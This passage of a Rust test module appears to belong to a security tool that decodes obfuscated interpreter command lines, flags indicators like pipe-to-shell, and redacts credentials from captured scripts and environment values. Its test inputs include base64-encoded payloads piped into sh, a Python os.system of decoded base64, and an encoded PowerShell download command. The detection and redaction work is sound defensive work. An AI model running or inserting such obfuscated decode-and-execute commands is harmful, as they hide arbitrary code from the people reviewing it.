        let i = interpreter_context("pwsh", "/usr/bin/pwsh", &cmdline).unwrap();
        assert!(
            i.decoded_payloads
                .iter()
                .any(|p| p.contains("Invoke-WebRequest")),
            "{:?}",
            i.decoded_payloads
        );
        assert_no_secret(&i, "Syn7hetic");
        assert!(!i.inline_script.unwrap().contains(&utf16le_b64(&text)[..64]));
    }

    #[test]
    fn nested_blobs_holding_a_secret_are_masked() {
        let inner = b64("mysql -pSyn7hetic db");
        let outer = b64(&format!("echo {inner} | base64 -d | sh"));
        let cmdline = format!("bash -c echo {outer} | base64 -d | sh");
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        let stored = format!("{:?} {:?}", i.inline_script, i.decoded_payloads);
        assert!(
            !stored.contains(&outer) && !stored.contains(&inner),
            "{stored}"
        );
    }

    #[test]
    fn shell_payload_decoded_by_python_gets_shell_rules() {
        let blob = b64("mysql -pSyn7hetic db");
        let cmdline = format!("python3 -c import os,base64; os.system(base64.b64decode('{blob}'))");
        let i = interpreter_context("python3", "/usr/bin/python3", &cmdline).unwrap();
        assert!(!i.decoded_payloads.is_empty());
        assert_no_secret(&i, "Syn7hetic");
        assert!(!i.inline_script.unwrap().contains(&blob));
    }

    #[test]
    fn blob_glued_to_a_pipe_is_decoded_and_masked() {
        let blob = b64("mysql -pSyn7hetic db");
        let cmdline = format!("bash -c echo {blob}|base64 -d|sh");
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        assert!(!i.decoded_payloads.is_empty());
        assert!(!i.inline_script.clone().unwrap().contains(&blob));
        assert_no_secret(&i, "Syn7hetic");
    }

    #[test]
    fn credential_cut_by_truncation_is_dropped() {
        let filler = "echo a; ".repeat(MAX_SCRIPT_LEN / 8);
        let cmdline = format!(
            "bash -c {} curl https://admin:Syn7heticPassword@h/x",
            &filler[..filler.len() - 20]
        );
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        assert_no_secret(&i, "Syn7het");
    }

    fn base64_of_len(n: usize) -> String {
        use base64::Engine as _;
        let mut payload = "echo a; ".repeat(n / 8);
        payload.push_str("mysql -pSyn7hetic");
        base64::engine::general_purpose::STANDARD.encode(payload)
    }

    #[test]
    fn malformed_input_does_not_panic() {
        let odd_utf16 = {
            use base64::Engine as _;
            base64::engine::general_purpose::STANDARD.encode([
                b'a', 0, b'b', 0, 0xD8, 0xD8, b'c', 0, b'd', 0, b'e', 0, b'f', 0, b'g', 0, b'h',
            ])
        };
        for cmdline in [
            "pwsh -e".to_string(),
            "pwsh -e ====================".to_string(),
            format!("pwsh -e {odd_utf16}"),
            "bash -c \u{0}\u{a0}--password\u{3000}".to_string(),
            format!("bash -c {}", "'\"$(`".repeat(5000)),
            format!("python3 -c {}", "ü".repeat(10_000)),
        ] {
            let _ = interpreter_context("pwsh", "/usr/bin/pwsh", &cmdline);
            let _ = interpreter_context("bash", "/bin/bash", &cmdline);
            let _ = interpreter_context("python3", "/usr/bin/python3", &cmdline);
        }
    }

    #[test]
    fn decodes_base64_payload() {
        use base64::Engine as _;
        let payload = "echo hello world from a decoded script";
        let b64 = base64::engine::general_purpose::STANDARD.encode(payload);
        let cmdline = format!("bash -c echo {b64} | base64 -d | sh");
        let i = interpreter_context("bash", "/bin/bash", &cmdline).unwrap();
        assert!(
            i.decoded_payloads
                .iter()
                .any(|p| p.contains("decoded script")),
            "expected decoded payload, got {:?}",
            i.decoded_payloads
        );
        assert!(i.indicators.contains(&"base64_decode".to_string()));
        assert!(i.indicators.contains(&"pipe_to_shell".to_string()));
    }

    #[test]
    fn non_interpreter_yields_none() {
        assert!(interpreter_context("ls", "/bin/ls", "ls -la /tmp").is_none());
    }

    #[test]
    fn redacts_secret_env_values() {
        assert_eq!(
            sanitize_env_value("AWS_SECRET_ACCESS_KEY", "abc123"),
            "***redacted***"
        );
        assert_eq!(sanitize_env_value("API_TOKEN", "xyz"), "***redacted***");
        assert_eq!(sanitize_env_value("PATH", "/usr/bin"), "/usr/bin");
    }

    #[test]
    fn f83_proxy_credentials_are_redacted() {
        assert_eq!(
            sanitize_env_value("HTTPS_PROXY", "http://bob:hunter2@proxy:3128"),
            "http://***redacted***@proxy:3128"
        );
        assert_eq!(
            sanitize_env_value("http_proxy", "http://u@p:1/x,https://a:b@q:2"),
            "http://***redacted***@p:1/x,https://***redacted***@q:2"
        );
        assert_eq!(
            sanitize_env_value("NO_PROXY", "localhost,10.0.0.0/8"),
            "localhost,10.0.0.0/8"
        );
        assert!(ENV_ALLOWLIST.contains(&"https_proxy"));
    }

    #[test]
    fn truncate_respects_char_boundaries() {
        let s = "ααααα"; // 2 bytes per char
        let t = truncate(s, 5);
        assert!(t.ends_with('…'));
        // Must not panic and must be valid UTF-8 (implicit by String).
        assert!(t.len() <= s.len() + 3);
    }
}
